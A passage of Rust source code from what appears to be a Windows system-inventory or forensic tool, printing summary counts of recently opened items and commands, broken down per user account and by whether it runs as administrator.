            o.iter().filter(|i| i.get("Pinned").is_some()).count(),
            o.iter().filter(|i| i.get(LAST_OPENED).is_some()).count(),
            o.iter().filter(|i| i.get(OPENED_WITH).is_some()).count(),
            o.iter().filter(|i| i.get("Drive").is_some()).count(),
            o.iter().filter(|i| !i.key.contains('\\')).count(),
            o.iter().filter(|i| i.get("Still there").is_some()).count(),
            o.iter().filter(|i| !reasons(i).is_empty()).count()
        );
        // Per account, counts only
        let me = current_account();
        for (what, v) in [("commands", &c), ("opened", &o)] {
            let real: Vec<&SysItem> = v.iter().filter(|i| !i.key.ends_with(UNREADABLE)).collect();
            let accounts: BTreeSet<String> = real.iter().filter_map(|i| i.get(ACCOUNT)).map(str::to_lowercase).collect();
            println!(
                "{} as {}: {} accounts with some, {} of other accounts; other accounts not read: {}",
                what,
                if win::is_admin() { "administrator" } else { "user" },
                accounts.len(),
                real.iter().filter(|i| i.get(ACCOUNT).is_some_and(|a| !a.eq_ignore_ascii_case(&me))).count(),
                v.iter().any(is_other_accounts_marker)
            );
        }
    }
}
